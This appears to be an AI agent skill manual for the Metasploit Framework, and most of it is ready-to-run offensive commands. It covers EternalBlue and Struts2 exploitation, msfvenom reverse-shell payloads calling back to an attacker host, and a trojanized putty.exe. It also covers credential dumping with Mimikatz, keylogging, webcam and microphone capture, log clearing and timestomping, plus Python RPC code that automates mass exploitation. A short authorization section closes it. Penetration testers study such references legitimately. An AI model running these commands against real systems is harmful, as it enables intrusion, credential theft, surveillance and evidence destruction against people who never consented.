---
name: metasploit-framework
description: Comprehensive operational manual for Metasploit Framework — msfconsole, msfvenom, Meterpreter, database integration, RPC API automation, resource scripts, and post-exploitation modules in Kali Linux.
---

# Skill Manual: Metasploit Framework

## Overview & Scope
This skill manual provides exhaustive technical reference for the Metasploit Framework (`msfconsole`, `msfvenom`, `msfrpcd`) — the industry-standard exploitation and post-exploitation platform. Coverage spans: module search/discovery, exploit execution, payload generation with `msfvenom`, database-backed workspace management, Meterpreter post-exploitation, resource script automation, and RPC API integration with `pymetasploit3`.

All references are drawn from official Rapid7 documentation (https://docs.metasploit.com/) and the Metasploit GitHub Wiki.

---

## 1. `msfconsole` Core Workflow

### ESSENTIAL Commands

| Command | Description |
|---------|-------------|
| `search <keywords>` | Search modules by name, CVE, platform, author, type |
| `use <module_path>` | Select a module |
| `back` | Return to main msfconsole prompt |
| `show options` | Display configurable options for current module |
| `show info` / `info` | Detailed module description, references, authors |
| `show payloads` | List compatible payloads for selected exploit |
| `show targets` | List target OS/version indexes |
| `show advanced` | Show advanced tuning options |
| `show encoders` | List available payload encoders |
| `show nops` | List NOP generators |
| `set <OPTION> <value>` | Set a module option |
| `setg <OPTION> <value>` | Set a global option (persists across modules) |
| `unset <OPTION>` | Unset a module option |
| `unsetg <OPTION>` | Unset a global option |
| `check` | Check if target is vulnerable (non-destructive) |
| `run` / `exploit` | Execute the module |
| `background` / `bg` | Background current session to handle multiple |
| `sessions -l` | List all active sessions |
| `sessions -i <id>` | Interact with a session |
| `sessions -k <id>` | Kill a session |
| `sessions -K` | Kill all sessions |
| `sessions -u <id>` | Upgrade a shell session to Meterpreter |
| `sessions -C <cmd> -i <id>` | Run a command on a Meterpreter session |
| `connect <host> <port>` | Built-in netcat clone |
| `jobs -l` | List background jobs |
| `jobs -k <id>` | Kill a background job |
| `load <plugin>` | Load a framework plugin |
| `save` | Save global datastore to disk (`~/.msf4/config`) |
| `makerc <path>` | Save session history as a resource (.rc) file |
| `resource <path>` | Execute commands from a resource file |
| `irb` | Drop into interactive Ruby shell |
| `version` | Show Metasploit Framework version |
| `spool <path>` | Record all console output to a file |
| `db_status` | Check PostgreSQL database connection status |

### Search Syntax

```
search type:exploit platform:windows cve:2017-0143
search name:mysql type:auxiliary
search author:hdm type:post platform:linux
search cve:2021 author:jduck
search type:auxiliary http html title
search type:post platform:windows action:gather
```

### Inline Option Setting (MSF6+)

Options can be set directly with `run`:
```
run rhosts=192.168.1.0/24 httptrace=true threads=10
run rhost=10.0.0.5 lhost=10.0.0.1 payload=windows/x64/meterpreter/reverse_tcp
```

### Global vs Runtime Context

- `set` → current module's datastore (reset on `back`)
- `setg` → global datastore (persists across `back`). Persist with `save`.
- `save` → writes global datastore to `~/.msf4/config`

---

## 2. Module Types & Categories

### Module Type Taxonomy

| Module Prefix | Purpose | Count (approx) | Key Examples |
|---------------|---------|----------------|--------------|
| **`exploit/`** | Actively exploit a vulnerability | 2300+ | `exploit/windows/smb/ms17_010_eternalblue` |
| **`auxiliary/`** | Recon, scanning, fuzzing, DOS | 1300+ | `auxiliary/scanner/portscan/tcp`, `auxiliary/scanner/http/title` |
| **`post/`** | Post-exploitation (after session) | 500+ | `post/windows/gather/hashdump`, `post/linux/gather/enum_system` |
| **`payload/`** | Payloads for exploits | 600+ | `payload/windows/x64/meterpreter/reverse_tcp` |
| **`encoder/`** | Payload encoding/obfuscation | 30+ | `encoder/x86/shikata_ga_nai` |
| **`nop/`** | NOP sled generators | 10+ | `nop/x86/opty2` |
| **`evasion/`** | Evasion modules (MSF6+) | 10+ | `evasion/windows/windows_defender_exe` |

### Key Auxiliary Scanner Subcategories

```
auxiliary/scanner/dcerpc/       - RPC endpoint mapping
auxiliary/scanner/discovery/    - ARP sweeps, UDP probes
auxiliary/scanner/ftp/          - FTP version, anonymous access
auxiliary/scanner/http/         - Directory traversal, title grab, robots.txt
auxiliary/scanner/mssql/        - MSSQL detection, login
auxiliary/scanner/mysql/        - MySQL version, login, hash dump
auxiliary/scanner/netbios/      - NetBIOS name enumeration
auxiliary/scanner/portscan/     - TCP connect scanner
auxiliary/scanner/smb/          - SMB version, shares, pipe auditing
auxiliary/scanner/smtp/         - SMTP version, open relay
auxiliary/scanner/snmp/         - SNMP community brute, enumeration
auxiliary/scanner/ssh/          - SSH version, login
auxiliary/scanner/telnet/       - Telnet version, login
auxiliary/scanner/vnc/          - VNC authentication
auxiliary/scanner/ssl/          - SSL/TLS scanning (Heartbleed, etc.)
auxiliary/scanner/http/wordpress/  - WordPress enumeration
```

---

## 3. Exploitation Workflow

### Complete Exploitation Lifecycle

```bash
# Step 1: Start msfconsole with database
msfdb init          # One-time database setup
msfconsole

# Step 2: Import nmap scan results
db_import scan_output.xml
hosts               # List hosts in workspace
services            # List discovered services

# Step 3: Search for relevant exploits
search type:exploit smb
search cve:2017-0143

# Step 4: Select, configure, and check
use exploit/windows/smb/ms17_010_eternalblue
show options
set RHOSTS 192.168.1.10
set LHOST 10.0.0.1
check               # Non-destructive vulnerability check

# Step 5: Select payload and execute
show payloads
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LPORT 4444
exploit

# Step 6: Post-exploitation
sessions -l
sessions -i 1
getuid
sysinfo
hashdump
```

### Multi-target Exploitation

```bash
use exploit/multi/http/struts2_code_exec_classloader
set RHOSTS file:/tmp/targets.txt    # File with one IP per line
set LHOST 10.0.0.1
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set threads 10
exploit -j                          # Run as background job
jobs -l                             # Monitor job status
```

---

## 4. `msfvenom` — Payload Generation

### Basic Syntax

```bash
msfvenom -p <payload> [options] -f <format> -o <output_file>
```

### Key Options

| Flag | Description |
|------|-------------|
| `-p, --payload <payload>` | Payload to generate. Use `-` for stdin custom |
| `-f, --format <format>` | Output format: `exe`, `elf`, `raw`, `python`, `c`, `powershell`, `vbs`, `war`, `php`, `asp`, `dll`, `msi` |
| `-o, --out <path>` | Save payload to file |
| `-e, --encoder <encoder>` | Apply encoder (e.g. `x86/shikata_ga_nai`) |
| `-i, --iterations <n>` | Encoding iterations (more = better evasion, larger payload) |
| `-b, --bad-chars <chars>` | Characters to avoid: `'\x00\x0a\x0d'` |
| `-a, --arch <arch>` | Architecture: `x86`, `x64` |
| `--platform <platform>` | Target platform: `windows`, `linux`, `android`, `osx` |
| `-n, --nopsled <length>` | Prepend NOP sled of given length |
| `-s, --space <length>` | Maximum payload size (truncate if needed) |
| `-x, --template <path>` | Custom executable as template |
| `-k, --keep` | Preserve template's original behavior (run payload as new thread) |
| `-v, --var-name <name>` | Variable name for script output formats |
| `--smallest` | Generate smallest possible payload |
| `--list` / `-l` | List payloads, encoders, formats, platforms |

### Listing

```bash
msfvenom -l payloads           # List all payloads with descriptions
msfvenom -l encoders           # List encoders
msfvenom -l nops               # List NOP generators
msfvenom -l formats            # List output formats
msfvenom -l platforms          # List platforms
```

### Payload Architecture

- **Singles**: Self-contained, fire-and-forget. `windows/shell_bind_tcp`
- **Stagers**: Small stub that downloads the full payload. `windows/meterpreter/reverse_tcp` — the `/` indicates stager + stage
- **Staged**: `windows/meterpreter/reverse_tcp` — HTTP stager pulls Meterpreter DLL
- **Stageless**: `windows/meterpreter_reverse_tcp` — underscore `_` = all-in-one, larger

### Common Payload Examples

```bash
# Windows x64 Meterpreter reverse TCP (stageless, larger but more reliable)
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f exe -o reverse.exe

# Linux x86 reverse shell (single, no stager)
msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f elf -o shell.elf

# PHP Meterpreter
msfvenom -p php/meterpreter_reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f raw -o shell.php

# Python reverse shell (single line)
msfvenom -p cmd/unix/reverse_python LHOST=10.0.0.1 LPORT=4444 -f raw

# Encoded Windows payload with bad char avoidance
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 \
    -e x86/shikata_ga_nai -i 5 -b '\x00\x0a\x0d' -f exe -o encoded.exe

# Inject into legitimate executable (template)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 \
    -x putty.exe -k -f exe -o putty_backdoor.exe

# Powershell one-liner
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 \
    -f psh-reflection -o payload.ps1

# WAR (Java web application archive)
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f war -o shell.war

# Stageless vs Staged comparison
# Staged (smaller initial payload, requires network callback)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f exe -o staged.exe
# Stageless (larger, fully self-contained)
msfvenom -p windows/meterpreter_reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f exe -o stageless.exe
```

---

## 5. Database Integration (PostgreSQL-backed)

### Setup & Connection

```bash
msfdb init              # Initialize PostgreSQL database (one-time)
msfdb start             # Start database service
msfdb status            # Check database status
msfdb reinit            # Wipe and recreate database
```

Within `msfconsole`:
```
db_status                       # Check connection
db_connect <conn_string>        # Manual connection
db_disconnect                   # Disconnect
```

### Workspace Management

```
workspace                       # List workspaces, show current
workspace <name>                # Switch to workspace
workspace -a <name>             # Create and switch to new workspace
workspace -d <name>             # Delete workspace
```

### Host & Service Import

```
db_import scan_output.xml       # Import nmap XML, Nessus, Nexpose, OpenVAS
db_import scan_output.nessus    # Import Nessus scan
db_import openvas-report.xml    # Import OpenVAS/GVM report

db_nmap -sS -sV -T4 192.168.1.0/24   # Run nmap, auto-import results
db_nmap --script=vuln -p- 10.0.0.5   # NSE scripts, auto-stored
```

### Database Query Commands

```
hosts                           # List all hosts in workspace
hosts -c address,os_name,os_flavor,os_sp,purpose  # Specific columns
hosts -S linux                  # Search hosts by keyword
hosts -u                        # Only show "up" hosts

services                        # List all discovered services
services -p 443                 # Filter services by port
services -S http                # Search services by name keyword
services -s open                # Only show open ports
services -c port,proto,name,info  # Show specific columns

creds                           # List captured credentials
vulns                           # List identified vulnerabilities
loot                            # List captured loot (files, hashes)
notes                           # List stored notes

analyze                         # Auto-analyze hosts, suggest modules
analyze -a                      # Full analysis across all hosts
```

### Export

```
db_export -f xml /tmp/db_export.xml     # Export entire workspace as XML
db_export -f pwdump /tmp/hashes.txt     # Export credential hashes
```

---

## 6. Meterpreter — Post-Exploitation

### Core Commands

| Command | Description |
|---------|-------------|
| `help` | Full command listing with categories |
| `sysinfo` | OS, architecture, hostname, language |
| `getuid` | Current user context |
| `getpid` | Current process ID |
| `getsystem` | Attempt SYSTEM/root privilege escalation |
| `ps` | List running processes |
| `migrate <PID>` | Migrate Meterpreter to another process (stealth) |
| `shell` | Drop into system command shell (cmd.exe, /bin/sh) |
| `execute -f <cmd> [-H] [-c]` | Execute command. `-H`=hidden, `-c`=channelized |
| `clearev` | Clear Windows event logs |
| `uuid` / `guid` | Get payload/session identifiers |
| `sleep <seconds>` | Go dormant (reconnect after interval) |
| `idletime` | User idle time on target |

### File System

| Command | Description |
|---------|-------------|
| `ls`, `cd`, `pwd` / `getwd` | Navigation |
| `cat <file>` | Read file contents |
| `download <remote> [local]` | Exfiltrate file from target |
| `upload <local> [remote]` | Upload file to target |
| `edit <file>` | Edit file using local $EDITOR |
| `mkdir`, `rmdir` | Directory management |
| `rm <file>` | Delete file |
| `search -f <pattern>` | Find files by pattern |
| `checksum md5/sha1 <file>` | File hash |

### Credential Access

| Command | Description |
|---------|-------------|
| `hashdump` | Dump SAM database (Windows NTLM hashes) |
| `run post/windows/gather/hashdump` | Extended hash dump via post module |
| `run post/windows/gather/smart_hashdump` | More thorough hash extraction |
| `run post/linux/gather/hashdump` | Dump Linux /etc/shadow |
| `load kiwi` | Load Mimikatz extension |
| `kiwi_cmd sekurlsa::logonpasswords` | Dump credentials from LSASS memory |
| `run post/multi/gather/env` | Gather environment variables, sensitive tokens |
| `steal_token <PID>` | Impersonate a user's token |
| `drop_token` | Relinquish token |
| `rev2self` | Revert to original token |

### Networking & Pivoting

| Command | Description |
|---------|-------------|
| `ifconfig` / `ipconfig` | Network interface information |
| `route` | View/modify routing table |
| `portfwd add -l <Lport> -p <Rport> -r <Rhost>` | Local port forwarding to internal network |
| `portfwd list` / `portfwd delete -l <Lport>` | List/delete port forwards |
| `portfwd flush` | Remove all port forwards |
| `arp` | ARP cache |
| `netstat` | Network connections |
| `resolve <hostname>` | DNS resolution from target's perspective |
| `pivot add -t pipe -l <bind_addr> -n <name> -a <arch> -p <platform>` | Create named pipe pivot listener |

### Surveillance

| Command | Description |
|---------|-------------|
| `screenshot` | Capture desktop screenshot (JPEG) |
| `keyscan_start` | Start keylogger |
| `keyscan_dump` | Dump captured keystrokes |
| `keyscan_stop` | Stop keylogger |
| `webcam_list` | List available webcams |
| `webcam_snap` | Take webcam snapshot |
| `webcam_stream` | Stream webcam feed |
| `record_mic` | Record audio from microphone |
| `play <file>` | Play audio file on target |

### Timestomp & Anti-Forensics

| Command | Description |
|---------|-------------|
| `timestomp <file> -a` | Reset all MACE timestamps to current time |
| `timestomp <file> -c "01/01/2020 12:00:00"` | Set custom creation time |
| `timestomp <file> -v` | View current timestamps |

---

## 7. Resource Scripts (.rc) — Automation

### Creating Resource Scripts

**Method 1: Record session with `makerc`**
```
msf6 > makerc ~/engage_client.rc
```

**Method 2: Write manually**
```ruby
# File: auto_exploit.rc
workspace -a client_audit_2024
db_import /workspace/nmap_scan.xml
hosts -u
services -p 445 -s open
use auxiliary/scanner/smb/smb_version
set RHOSTS file:/tmp/smb_targets.txt
run
use exploit/windows/smb/ms17_010_eternalblue
set PAYLOAD windows/x64/meterpreter/bind_tcp
set RHOSTS file:/tmp/vulnerable_targets.txt
run -j
jobs -l
```

**Method 3: ERB Templates with embedded Ruby**
```ruby
# File: dynamic_scan.rc
workspace -a http_title_grab
db_nmap -Pn -T4 -n -v -p 80,443 --open 192.168.33.0/24
use auxiliary/scanner/http/title
<ruby>
used_hosts = framework.db.hosts.map(&:address).join(' ')
run_single("set RHOSTS #{used_hosts}")
</ruby>
run
```

### Executing Resource Files

```bash
# From command line at startup
msfconsole -r auto_exploit.rc -q

# From within msfconsole
msf6 > resource /path/to/script.rc
```

---

## 8. RPC API — Programmatic Control

### JSON-RPC (Modern REST API)

**Start service:**
```bash
bundle exec thin --rackup msf-json-rpc.ru --address 0.0.0.0 --port 8081 --environment production --tag msf-json-rpc start
```

**Key JSON-RPC Methods:**

```json
// Check database status
{"jsonrpc": "2.0", "method": "db.status", "id": 1, "params": []}

// List workspaces
{"jsonrpc": "2.0", "method": "db.workspaces", "id": 1, "params": []}

// Search modules
{"jsonrpc": "2.0", "method": "module.search", "id": 1, "params": ["psexec author:egypt arch:x64"]}

// Get module info
{"jsonrpc": "2.0", "method": "module.info", "id": 1, "params": ["exploit", "exploit/windows/smb/ms17_010_eternalblue"]}

// Check vulnerability
{"jsonrpc": "2.0", "method": "module.check", "id": 1, "params": ["exploit", "exploit/windows/smb/ms17_010_eternalblue", {"RHOST": "192.168.123.13"}]}

// Run exploit (returns UUID for polling)
{"jsonrpc": "2.0", "method": "module.run", "id": 1, "params": ["exploit", "exploit/windows/smb/ms17_010_eternalblue", {"RHOST": "192.168.123.13", "PAYLOAD": "windows/x64/meterpreter/reverse_tcp", "LHOST": "10.0.0.1", "LPORT": "4444"}]}

// Poll module execution status
{"jsonrpc": "2.0", "method": "module.running_stats", "id": 1, "params": []}

// Get module results
{"jsonrpc": "2.0", "method": "module.results", "id": 1, "params": ["<UUID>"]}

// Acknowledge and free results
{"jsonrpc": "2.0", "method": "module.ack", "id": 1, "params": ["<UUID>"]}

// List sessions
{"jsonrpc": "2.0", "method": "session.list", "id": 1, "params": []}

// Run command on session
{"jsonrpc": "2.0", "method": "session.shell_write", "id": 1, "params": ["<session_id>", "whoami\\n"]}

// Read session output
{"jsonrpc": "2.0", "method": "session.shell_read", "id": 1, "params": ["<session_id>"]}

// Report host to database
{"jsonrpc": "2.0", "method": "db.report_host", "id": 1, "params": [{"workspace": "default", "host": "10.0.0.1", "state": "alive", "os_name": "Windows"}]}

// Report vulnerability to database
{"jsonrpc": "2.0", "method": "db.report_vuln", "id": 1, "params": [{"workspace": "default", "host": "10.0.0.1", "name": "EternalBlue", "refs": ["CVE-2017-0143"]}]}

// Analyze host for module suggestions
{"jsonrpc": "2.0", "method": "db.analyze_host", "id": 1, "params": [{"workspace": "default", "host": "10.0.0.1"}]}
```

### Messagepack RPC (Legacy `msfrpcd`)

**Start daemon:**
```bash
msfrpcd -P password -S -U msf -a 127.0.0.1 -p 55553
```

**RPC API Groups:**

| Group | Key Methods |
|-------|-------------|
| **auth** | `login`, `logout`, `token_add`, `token_generate`, `token_list`, `token_remove` |
| **core** | `add_module_path`, `module_stats`, `reload_modules`, `save`, `setg`, `unsetg`, `thread_list`, `version`, `stop` |
| **console** | `create`, `destroy`, `list`, `write`, `read`, `session_detach`, `session_kill`, `tabs` |
| **job** | `list`, `info`, `stop` |
| **module** | `exploits`, `auxiliary`, `post`, `payloads`, `encoders`, `nops`, `info`, `options`, `compatible_payloads`, `compatible_sessions`, `encode`, `execute` |
| **plugin** | `load`, `unload`, `loaded` |
| **session** | `list`, `stop`, `shell_read`, `shell_write`, `meterpreter_write`, `meterpreter_read`, `meterpreter_run_single`, `meterpreter_script`, `meterpreter_session_detach`, `meterpreter_session_kill`, `compatible_modules`, `shell_upgrade`, `ring_clear`, `ring_last`, `ring_put` |

### `pymetasploit3` Python Library (v1.0.6)

**Install**: `pip install pymetasploit3`
**PyPI**: https://pypi.org/project/pymetasploit3/

**Basic Usage:**

```python
from pymetasploit3.msfrpc import MsfRpcClient

# Connect to msfrpcd
client = MsfRpcClient('password', server='127.0.0.1', port=55553, ssl=True)

# List module types
exploits = client.modules.exploits
auxiliaries = client.modules.auxiliary
posts = client.modules.post
payloads = client.modules.payloads

# Get module info
info = client.modules.info('exploit', 'exploit/windows/smb/ms17_010_eternalblue')
print(info['name'], info['description'], info['references'])

# Use a module
exploit = client.modules.use('exploit', 'exploit/windows/smb/ms17_010_eternalblue')
exploit['RHOSTS'] = '192.168.1.10'
exploit['PAYLOAD'] = 'windows/x64/meterpreter/reverse_tcp'
exploit['LHOST'] = '10.0.0.1'
exploit['LPORT'] = 4444

# Check vulnerability
job_id, uuid = exploit.check()

# Execute exploit
job_id, uuid = exploit.execute(payload='windows/x64/meterpreter/reverse_tcp')

# List and manage sessions
sessions = client.sessions.list
for sid, sinfo in sessions.items():
    print(f"Session {sid}: {sinfo['type']} ({sinfo['info']})")

# Interact with a shell session
shell = client.sessions.session('1')
shell.write('whoami\n')
output = shell.read()
print(output)

# Interact with a Meterpreter session
meterp = client.sessions.session('2')
meterp.write('sysinfo\n')
output = meterp.read()
print(output)

# Run a Meterpreter command directly
result = client.sessions.session('2').run_with_output('hashdump')
print(result)

# Stop a session
client.sessions.session('1').stop()

# List running jobs
jobs = client.jobs.list
for jid, jinfo in jobs.items():
    print(f"Job {jid}: {jinfo['name']}")

# Stop a job
client.jobs.stop('0')

# List consoles
consoles = client.consoles.list
for cid, cinfo in consoles.items():
    print(f"Console {cid}")

# Create a new console and execute commands
console = client.consoles.console()
console.write('use auxiliary/scanner/portscan/tcp\n')
console.write('set RHOSTS 192.168.1.0/24\n')
console.write('run\n')
output = console.read()
print(output['data'])

# Close connections
console.destroy()
client.logout()
```

**Alternative pymetasploit3 Library (`metasploit` PyPI package):**

```bash
pip install metasploit
```

```python
from metasploit.msfrpc import MsfRpcClient

client = MsfRpcClient('password', server='127.0.0.1', port=55553)
exploit = client.modules.use('exploit', 'exploit/multi/handler')
exploit['PAYLOAD'] = 'windows/meterpreter/reverse_tcp'
exploit['LHOST'] = '10.0.0.1'
exploit['LPORT'] = 4444
exploit.execute()

# Wait for sessions
import time
while not client.sessions.list:
    time.sleep(1)

for sid in client.sessions.list:
    shell = client.sessions.session(sid)
    shell.write('getuid\n')
    print(shell.read())
```

---

## 9. Multi-Handler (Payload Listener)

```bash
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.0.1
set LPORT 4444
set ExitOnSession false           # Keep listening after first session
exploit -j                        # Run as background job
```

This is essential for:
- Catching reverse shell callbacks from payloads generated with `msfvenom`
- Listening for multiple concurrent sessions
- Auto-migration and persistence on session establishment

### Advanced Handler Options

```
set AutoRunScript post/windows/manage/migrate    # Auto-migrate on connect
set AutoSystemInfo true                           # Auto-gather system info
set InitialAutoRunScript "post/windows/manage/smart_migrate"
set EnableStageEncoding true                      # Stage encoding for evasion
set StageEncoder x64/xor                          # Stage encoder selection
set StageEncodingFallBack true
set SessionCommunicationTimeout 0                  # Never timeout sessions
set SessionExpirationTimeout 604800               # 7-day session expiration
```

---

## 10. Complete Engagement Workflow

### Phase 1: Reconnaissance (nmap → Metasploit)
```bash
# Generate nmap scan with service detection
nmap -sS -sV -O -sC -T4 -oX engage_scan.xml 10.0.0.0/24

# Start msfconsole
msfconsole -q

# Import scan
workspace -a engagement_2024
db_import engage_scan.xml
hosts -u
services -s open

# Auto-analyze for matching modules
analyze
```

### Phase 2: Targeted Exploitation
```
# Filter high-value targets
services -p 445 -s open
vulns

# Exploit identified vulnerabilities
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 10.0.0.5
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.0.1
check
exploit -j
```

### Phase 3: Post-Exploitation & Evidence Collection
```
sessions -i 1
sysinfo
getuid
getsystem            # Privilege escalation if not admin/SYSTEM
hashdump             # Credential dumping
run post/windows/gather/credentials/credential_collector
run post/windows/gather/enum_domain
run post/windows/gather/enum_shares
screenshot           # Evidence capture
download "C:\\Users\\Administrator\\Desktop\\sensitive.txt" /loot/
background

# Pivot to internal networks via compromised host
sessions -i 1
route add 192.168.100.0 255.255.255.0 1
route print
```

### Phase 4: Cleanup & Reporting
```
sessions -K          # Kill all sessions
jobs -K              # Kill all jobs
db_export -f xml /workspace/engagement_report.xml
spool /workspace/msf_session.log stop
workspace -d engagement_2024   # Delete workspace
exit
```

---

## 11. Legal & Ethical Guidelines

- **Only exploit systems you own or have explicit written authorization for.**
- Always confirm scope boundaries in Rules of Engagement (RoE) before exploitation.
- Use `check` before `exploit` to verify vulnerabilities non-destructively.
- Isolate each engagement in a separate `workspace` to maintain data separation.
- Capture detailed logs (`spool`) and export final reports for client deliverables.
- Do not leave active sessions or listeners running after engagement completion.
- Report all findings through proper channels to `vulnerability-triage-manager`.

---

## References

| Resource | URL |
|----------|-----|
| Metasploit Official Docs | https://docs.metasploit.com/ |
| GitHub Wiki | https://github.com/rapid7/metasploit-framework/wiki |
| msfvenom Guide | https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html |
| Resource Scripts | https://docs.rapid7.com/metasploit/resource-scripts/ |
| JSON-RPC Guide | https://docs.metasploit.com/docs/using-metasploit/advanced/RPC/how-to-use-metasploit-json-rpc.html |
| RPC API Reference | https://docs.rapid7.com/metasploit/standard-api-methods-reference/ |
| Meterpreter Commands | https://docs.rapid7.com/metasploit/manage-meterpreter-and-shell-sessions/ |
| pymetasploit3 PyPI | https://pypi.org/project/pymetasploit3/ |
| Metasploit Unleashed | https://www.offensive-security.com/metasploit-unleashed/ |
| Metasploit Module Index | https://docs.metasploit.com/docs/modules.html |
